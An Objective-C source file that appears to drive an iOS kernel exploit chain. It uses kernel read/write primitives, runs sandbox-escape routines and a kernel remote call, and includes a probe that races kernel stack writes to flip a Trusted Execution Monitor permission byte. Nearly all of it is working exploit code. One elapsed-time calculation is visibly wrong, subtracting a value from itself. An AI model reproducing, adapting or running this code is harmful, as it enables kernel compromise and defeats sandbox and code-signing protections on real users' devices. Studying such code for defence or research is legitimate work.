#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>

#import <os/log.h>

static void DemoLog(NSString* line) {
    os_log_info(OS_LOG_DEFAULT, "[Demo] %{public}@", line);
    NSLog(@"[Demo] %@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}


void DemoRunSbxEscape(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBX krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"SBX krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBX RemoteCall layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      DemoLog(@"SBX RemoteCall layout resolved OK");
      NSError* error = nil;
      BOOL passed = krw_duo_sbx_escape(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"SBX RemoteCall retained unsafe state; restoring socket carrier anyway before exit");
          passed = NO;
      }
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBX KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX ESCAPE PASS");
      finish(passed);
    });
}


void DemoRunSbxKrw(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBK krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBK layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* error = nil;
      BOOL passed = krw_duo_patch_sbx_krw(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX KRW ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBK KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX KRW ESCAPE PASS");
      finish(passed);
    });
}

#import <pthread.h>
#import <mach/mach.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <fcntl.h>
#import <sys/signal.h>
#import <errno.h>
#import <unistd.h>
#import <stdatomic.h>
#import <dlfcn.h>

extern int csops(pid_t pid, unsigned int ops, void* useraddr, size_t usersize);
extern kern_return_t vm_protect(vm_map_t target_task, vm_address_t address, vm_size_t size, boolean_t set_maximum, vm_prot_t new_protection);

typedef kern_return_t (*P1jRemapFn)(uint32_t target, uint64_t* addr, uint64_t size, uint64_t mask, uint32_t flags, uint32_t src, uint64_t src_addr, int copy, int* cur_prot, int* max_prot, uint32_t inheritance);
typedef kern_return_t (*P1jProtFn)(uint32_t target, uint64_t addr, uint64_t size, int set_max, int prot);
typedef kern_return_t (*P1jDeallocFn)(uint32_t target, uint64_t addr, uint64_t size);
typedef int (*P1jProcPidInfoFn)(int pid, int flavor, uint64_t arg, void* buf, int size);

#define TXMP1_LOG(fmt, ...) do { \
    NSString* _l = [NSString stringWithFormat:(fmt), ##__VA_ARGS__]; \
    NSLog(@"[TXMP1] %@", _l); \
    fprintf(stdout, "[TXMP1] %s\n", [_l UTF8String]); fflush(stdout); \
} while (0)

static uint64_t gKmapMin = 0;
static uint64_t gKmapMax = 0;

static uint64_t P1jRd64(const uint8_t* p) {
    uint64_t v = 0;
    memcpy(&v, p, 8);
    return v;
}
static uint32_t P1jRd32(const uint8_t* p) {
    uint32_t v = 0;
    memcpy(&v, p, 4);
    return v;
}

static BOOL TXMP1Read(uint64_t addr, void* out, size_t size) {
    if (size == 0) return YES;
    if (addr < 0xffff800000000000ULL) return NO;
    return krw_kreadbuf(addr, out, size) == KRWStatusOK;
}
static uint64_t TXMP1Read64(uint64_t addr) {
    uint64_t v = 0;
    TXMP1Read(addr, &v, 8);
    return v;
}

static volatile int gEStage = 0;
static volatile int gEStop = 0;
static volatile int gJOp = 0;
static volatile uint64_t gEPort = 0;
static volatile uint64_t gECycles = 0;

static void* P1jWorker(void* arg) {
    (void)arg;
    gEPort = (uint64_t)pthread_mach_thread_np(pthread_self());
    char exePathBuf[1024];
    memset(exePathBuf, 0, sizeof(exePathBuf));
    @autoreleasepool {
        NSString* exePath = [[NSBundle mainBundle] executablePath];
        if (exePath) strlcpy(exePathBuf, [exePath UTF8String], sizeof(exePathBuf));
    }
    int fd = exePathBuf[0] ? open(exePathBuf, O_RDONLY) : -1;
    uint64_t maxOff = 0x40000;
    if (fd >= 0) {
        struct stat st;
        if (fstat(fd, &st) == 0 && st.st_size > 0x80000) maxOff = ((uint64_t)st.st_size - 0x40000) & ~0x3fffULL;
    }
    void* pAnon = mmap(NULL, 0x10000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
    void* pFileRW = (fd >= 0) ? mmap(NULL, 0x10000, PROT_READ, MAP_PRIVATE, fd, 0x4000) : MAP_FAILED;
    void* srcExec = (fd >= 0) ? mmap(NULL, 0x10000, PROT_READ | PROT_EXEC, MAP_PRIVATE, fd, 0x4000) : MAP_FAILED;
    uint8_t* csbuf = (uint8_t*)calloc(1, 0x10000);

    P1jRemapFn fnRemap = (P1jRemapFn)dlsym(RTLD_DEFAULT, "mach_vm_remap");
    P1jProtFn fnProt = (P1jProtFn)dlsym(RTLD_DEFAULT, "mach_vm_protect");
    P1jDeallocFn fnDealloc = (P1jDeallocFn)dlsym(RTLD_DEFAULT, "mach_vm_deallocate");
    P1jProcPidInfoFn fnPpi = (P1jProcPidInfoFn)dlsym(RTLD_DEFAULT, "proc_pidinfo");

    TXMP1_LOG(@"P1j worker started fd=%d maxOff=%#llx srcExec=%p fnRemap=%p fnProt=%p fnPpi=%p",
              fd, (unsigned long long)maxOff, srcExec, (void*)fnRemap, (void*)fnProt, (void*)fnPpi);
    gEStage = 1;
    uint64_t cyc = 0;
    static const unsigned int safeCsOps[10] = {0, 5, 6, 7, 10, 11, 14, 16, 17, 18};
    uint32_t selfTaskPort = (uint32_t)mach_task_self();

    while (!gEStop) {
        int op = gJOp;
        if (op == 0 && fd >= 0) {
            uint64_t off = ((cyc & 0x7fULL) * 0x4000ULL) % maxOff;
            off &= ~0x3fffULL;
            void* p = mmap(NULL, 0x8000, PROT_READ | PROT_EXEC, MAP_PRIVATE, fd, (off_t)off);
            if (p != MAP_FAILED) {
                volatile uint8_t a = *(volatile uint8_t*)p;
                volatile uint8_t b = *(volatile uint8_t*)((uint8_t*)p + 0x4000);
                (void)a; (void)b;
                munmap(p, 0x8000);
            }
        } else if (op == 1) {
            csops(getpid(), safeCsOps[cyc % 10], csbuf, 0x8000);
        } else if (op == 2) {
            if (fnRemap && fnDealloc && srcExec != MAP_FAILED) {
                uint64_t dst = 0;
                int curP = 0, maxP = 0;
                kern_return_t kr = fnRemap(selfTaskPort, &dst, 0x4000, 0, 1, selfTaskPort, (uint64_t)srcExec, (int)(cyc & 1), &curP, &maxP, 2);
                if (dst != 0) {
                    if (kr == 0 && fnProt) fnProt(selfTaskPort, dst, 0x4000, 0, (cyc & 2) ? 5 : 7);
                    fnDealloc(selfTaskPort, dst, 0x4000);
                }
            } else if (pAnon != MAP_FAILED) {
                mprotect(pAnon, 0x4000, (cyc & 1) ? (PROT_READ | PROT_EXEC) : (PROT_READ | PROT_WRITE));
            }
        } else if (op == 3) {
            if (fnPpi) fnPpi(getpid(), (int)((cyc % 24) + 1), 0, csbuf, 0x8000);
            mach_msg_type_number_t tcnt = 2048;
            task_info((task_t)selfTaskPort, (task_flavor_t)((cyc % 20) + 1), (task_info_t)(void*)csbuf, &tcnt);
        } else if (op == 4) {
            if (pFileRW != MAP_FAILED) {
                mprotect(pFileRW, 0x8000, PROT_READ | PROT_EXEC);
                mprotect(pFileRW, 0x8000, PROT_READ);
            }
            if (pAnon != MAP_FAILED) {
                mprotect(pAnon, 0x4000, PROT_READ | PROT_EXEC);
                mprotect(pAnon, 0x4000, PROT_READ | PROT_WRITE);
            }
        } else {
            usleep(1000);
        }
        cyc++;
        if ((cyc & 0x3f) == 0) gECycles = cyc;
    }
    gECycles = cyc;
    if (fd >= 0) close(fd);
    free(csbuf);
    return NULL;
}

typedef struct {
    uint64_t pAddr;
    uint64_t pairA;
    uint64_t csPtr;
    uint64_t regsX1;
    uint64_t modQ0;
    uint32_t na;
    uint32_t selOrig;
    int mode; // 1 = cs0==txmAS (1-write), 2 = regs.x1 overwrite needed
} P1jCand;

static int P1jScanStrict(uint64_t ksBase, uint64_t txmAS, uint8_t* buf, int opTag, int snapIdx,
                         uint32_t* selHist, P1jCand* m1List, int* nM1, int m1Cap,
                         P1jCand* m2List, int* nM2, int m2Cap, int* logBudget) {
    if (krw_kreadbuf(ksBase, buf, 0x4000) != KRWStatusOK) return -1;
    int strict = 0;
    for (uint32_t o = 0x40; o <= 0x3f80; o += 8) {
        uint64_t csPtr = P1jRd64(buf + o + 8);
        // Exact mathematical identity: pair slot is sp_new+0x38; [sp_new+0x40] = csPtr = sp_new+0x110 = pairA + 0xd8.
        if (csPtr != ksBase + o + 0xd8) continue;
        uint64_t pPtr = P1jRd64(buf + o);
        if ((pPtr & 7) || pPtr < csPtr || (pPtr - csPtr) > 0x60 || ((pPtr - csPtr) & 0xf)) continue;
        uint32_t pOff = (uint32_t)(pPtr - ksBase);
        if (pOff + 0x20 > 0x4000) continue;
        uint64_t q0 = P1jRd64(buf + pOff);
        uint32_t sel = (uint32_t)(q0 & 0xffffffffULL);
        uint32_t na = P1jRd32(buf + pOff + 0xc);
        uint32_t nout = P1jRd32(buf + pOff + 0x10);
        if (sel < 1 || sel > 56 || na > 7 || nout > 8) continue;
        uint64_t regs0 = P1jRd64(buf + o + 0x18); // sp_new + 0x50 = thread_stack_phys (physical addr, not VA)
        if (regs0 < 0x1000000ULL || regs0 >= 0xffffff0000000000ULL) continue;

        strict++;
        selHist[sel & 63]++;
        uint32_t csOff = (uint32_t)(csPtr - ksBase);
        uint64_t c0 = (csOff + 0x18 <= 0x4000) ? P1jRd64(buf + csOff) : 0;
        uint64_t c1 = (csOff + 0x10 <= 0x4000) ? P1jRd64(buf + csOff + 8) : 0;
        uint8_t b4 = (uint8_t)(q0 >> 32), b5 = (uint8_t)(q0 >> 40), b6 = (uint8_t)(q0 >> 48), b7 = (uint8_t)(q0 >> 56);
        if (*logBudget > 0) {
            (*logBudget)--;
            TXMP1_LOG(@"op%d s%d STRICT pOff=%#x sel=%u na=%u nout=%u b=%u,%u,%u,%u d=%llu c0=%#llx c1=%#llx regs0=%#llx isTxmAS=%d",
                      opTag, snapIdx, pOff, sel, na, nout, b4, b5, b6, b7,
                      (unsigned long long)(pPtr - csPtr), (unsigned long long)c0, (unsigned long long)c1,
                      (unsigned long long)regs0, (c0 == txmAS));
        }

        uint64_t pairA = ksBase + o;
        uint64_t modQ0 = (q0 & 0x0000ffff00000000ULL) | 0x0100000000000029ULL;
        if (c0 == txmAS && nout <= 1 && *nM1 < m1Cap) {
            int dup = 0;
            for (int k = 0; k < *nM1; k++) if (m1List[k].pAddr == pPtr) dup = 1;
            if (!dup) {
                P1jCand c = {pPtr, pairA, csPtr, pairA + 0x20, modQ0, na, sel, 1};
                m1List[(*nM1)++] = c;
            }
        }
        if (*nM2 < m2Cap) {
            int dup = 0;
            for (int k = 0; k < *nM2; k++) if (m2List[k].pAddr == pPtr) dup = 1;
            if (!dup) {
                P1jCand c = {pPtr, pairA, csPtr, pairA + 0x20, modQ0, na, sel, 2};
                m2List[(*nM2)++] = c;
            }
        }
    }
    return strict;
}

static BOOL P1jPairLive(const P1jCand* c) {
    uint64_t pv[2] = {0, 0};
    if (!TXMP1Read(c->pairA, pv, 16)) return NO;
    if (pv[0] != c->pAddr || pv[1] != c->csPtr) return NO;
    uint64_t q0 = TXMP1Read64(c->pAddr);
    uint32_t s = (uint32_t)(q0 & 0xffffffffULL);
    return (s >= 1 && s <= 56) ? YES : NO;
}

void DemoRunTxmProbe1(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      TXMP1_LOG(@"TXMP1 PROBE START v1j (strict txm frame fingerprint + 5-syscall carrier hunt + sel41 race)");
      int st = krw_init(^(NSString* line) { TXMP1_LOG(@"krw: %@", line); });
      if (st != KRWStatusOK) {
          TXMP1_LOG(@"krw_init failed cleanly: %@", krw_last_error());
          int ds0 = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d krw_init_clean_fail", ds0);
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      TXMP1_LOG(@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase);
      gKmapMin = 0xffffff8000000000ULL;
      gKmapMax = 0xffffffff00000000ULL;

      if (!RCDemoResolveTarget(nil)) {
          int dsl = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d layout_fail", dsl);
          finish(NO);
          return;
      }
      const RCDemoLayout* lay = RCDemoCurrentLayout();
      uint64_t selfProc = 0, selfTask = 0, firstThread = 0, firstTro = 0; uint32_t firstCtid = 0;
      RCDemoResolveProcByPID(getpid(), &selfProc);
      RCDemoResolveTaskForProc(selfProc, &selfTask, &firstThread, &firstTro, &firstCtid);
      uint64_t map = RCDemoPointerForAccess(TXMP1Read64(selfTask + 0x28));
      uint64_t pmap = RCDemoPointerForAccess(TXMP1Read64(map + 0x58));
      uint64_t txmAS = RCDemoPointerForAccess(TXMP1Read64(pmap + 0x88));
      uint64_t procRO = RCDemoPointerForAccess(TXMP1Read64(selfProc + 0x18));
      uint32_t csflags0 = 0;
      TXMP1Read(procRO + 0x24, &csflags0, 4);
      uint16_t asType24 = 0xffff;
      TXMP1Read(txmAS + 0x24, &asType24, 2);
      uint8_t allow0 = 0;
      TXMP1Read(txmAS + 0x30, &allow0, 1);
      TXMP1_LOG(@"txmAS=%#llx type24=%u allow0=%u csflags=%#x pmap=%#llx", (unsigned long long)txmAS, asType24, allow0, csflags0, (unsigned long long)pmap);

      gEStage = 0; gEStop = 0; gJOp = 0; gEPort = 0; gECycles = 0;
      pthread_t wth;
      pthread_create(&wth, NULL, P1jWorker, NULL);
      for (int i = 0; i < 3000 && gEStage != 1; i++) usleep(1000);
      for (int i = 0; i < 2000 && gEPort == 0; i++) usleep(1000);
      __sync_synchronize();

      uint64_t wThreadPort = 0;
      BOOL rok = RCDemoResolvePortKobject(lay->self_task, (mach_port_t)gEPort, &wThreadPort);
      uint64_t ksBase = 0;
      if (rok && wThreadPort >= gKmapMin && wThreadPort < gKmapMax) {
          uint64_t ksRaw = TXMP1Read64(wThreadPort + 0xf0);
          uint64_t ssRaw = TXMP1Read64(wThreadPort + 0x150);
          uint64_t ssCanon = RCDemoPointerForAccess(ssRaw);
          if ((ksRaw & 0x3fffULL) == 0 && ksRaw >= gKmapMin && ksRaw + 0x4000 <= gKmapMax && ssCanon >= ksRaw && ssCanon < ksRaw + 0x4000) {
              ksBase = ksRaw;
          }
      }
      TXMP1_LOG(@"wThreadPort=%#llx ksBase=%#llx (verified=%d)", (unsigned long long)wThreadPort, (unsigned long long)ksBase, ksBase != 0);

      uint8_t* buf = (uint8_t*)malloc(0x4000);
      P1jCand* m1List = (P1jCand*)calloc(64, sizeof(P1jCand));
      P1jCand* m2List = (P1jCand*)calloc(128, sizeof(P1jCand));
      // Sort helper for mode2: na==0 first (marshal never overwrites regs.x1 -> wide window)
      BOOL hit = NO;
      uint8_t allowAfter = allow0;

      if (ksBase && asType24 != 1) {
          for (int op = 0; op < 5 && !hit; op++) {
              gJOp = op;
              __sync_synchronize();
              usleep(30000);
              uint32_t selHist[64]; memset(selHist, 0, sizeof(selHist));
              int nM1 = 0, nM2 = 0, strictSum = 0, logBudget = 10;
              for (int s = 0; s < 4; s++) {
                  int r = P1jScanStrict(ksBase, txmAS, buf, op, s, selHist, m1List, &nM1, 64, m2List, &nM2, 128, &logBudget);
                  if (r > 0) strictSum += r;
                  usleep(15000);
              }
              // Build selector histogram summary string
              NSString* histStr = @"";
              for (int s = 1; s <= 56; s++) {
                  if (selHist[s]) histStr = [histStr stringByAppendingFormat:@"%u:%u ", s, selHist[s]];
              }
              TXMP1_LOG(@"op%d scan: strictSum=%d m1=%d m2=%d hist={%@} cyc=%llu", op, strictSum, nM1, nM2, histStr, (unsigned long long)gECycles);

              // Order m2List: na==0 entries first via simple partition into temp array
              P1jCand tmpM2[128];
              int idxM2 = 0;
              for (int k = 0; k < nM2; k++) if (m2List[k].na == 0) tmpM2[idxM2++] = m2List[k];
              for (int k = 0; k < nM2; k++) if (m2List[k].na != 0) tmpM2[idxM2++] = m2List[k];
              for (int k = 0; k < nM2; k++) m2List[k] = tmpM2[k];

              // Race for up to 5.0s total on this op group if any candidates exist (else move to next op quickly)
              if (nM1 == 0 && nM2 == 0) continue;
              struct timespec tsStart, tsNow, tsLog;
              clock_gettime(CLOCK_MONOTONIC, &tsStart);
              tsLog = tsStart;
              uint64_t wOK = 0, loops = 0;
              while (!hit) {
                  // Pass mode 1 candidates first
                  for (int k = 0; k < nM1 && !hit; k++) {
                      P1jCand* c = &m1List[k];
                      if (!P1jPairLive(c)) continue;
                      for (int r = 0; r < 32; r++) {
                          if (krw_kwrite64_exact_noreadback(c->pAddr, c->modQ0) == KRWStatusOK) wOK++;
                      }
                      uint8_t ab = 0;
                      TXMP1Read(txmAS + 0x30, &ab, 1);
                      if (ab & 1) { hit = YES; allowAfter = ab; }
                  }
                  // Pass mode 2 candidates (regs.x1 overwrite with tight live re-check)
                  for (int k = 0; k < nM2 && !hit; k++) {
                      P1jCand* c = &m2List[k];
                      if (!P1jPairLive(c)) continue;
                      krw_kwrite64_exact_noreadback(c->pAddr + 0x10, 0); // num_output_args = 0
                      for (int r = 0; r < 4; r++) {
                          if (krw_kwrite64_exact_noreadback(c->pAddr, c->modQ0) == KRWStatusOK) wOK++;
                          if (krw_kwrite64_exact_noreadback(c->regsX1, txmAS) == KRWStatusOK) wOK++;
                      }
                      uint8_t ab = 0;
                      TXMP1Read(txmAS + 0x30, &ab, 1);
                      if (ab & 1) { hit = YES; allowAfter = ab; }
                  }
                  loops++;
                  clock_gettime(CLOCK_MONOTONIC, &tsNow);
                  double elapsed = (double)(tsNow.tv_sec - tsStart.tv_sec) + (double)(tsNow.tv_nsec - tsNow.tv_nsec) / 1e9;
                  double sinceLog = (double)(tsNow.tv_sec - tsLog.tv_sec) + (double)(tsNow.tv_nsec - tsLog.tv_nsec) / 1e9;
                  if (sinceLog >= 1.0) {
                      tsLog = tsNow;
                      TXMP1_LOG(@"op%d race t=%.2fs loops=%llu wOK=%llu allowByte=%u cyc=%llu", op, elapsed, (unsigned long long)loops, (unsigned long long)wOK, allowAfter, (unsigned long long)gECycles);
                  }
                  if (elapsed >= 5.0) {
                      TXMP1_LOG(@"op%d race ended 5s loops=%llu wOK=%llu allowByte=%u cyc=%llu", op, (unsigned long long)loops, (unsigned long long)wOK, allowAfter, (unsigned long long)gECycles);
                      break;
                  }
              }
          }
      }

      TXMP1Read(txmAS + 0x30, &allowAfter, 1);
      gEStop = 1;
      __sync_synchronize();
      pthread_join(wth, NULL);
      uint32_t csflagsEnd = 0;
      TXMP1Read(procRO + 0x24, &csflagsEnd, 4);
      TXMP1_LOG(@"FINAL allowByte=%u hit=%d cycles=%llu csflags=%#x (init=%#x)", allowAfter, hit, (unsigned long long)gECycles, csflagsEnd, csflags0);
      free(buf);
      free(m1List);
      free(m2List);
      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d PASS", ds);
      finish(ds == KRWStatusOK);
    });
}
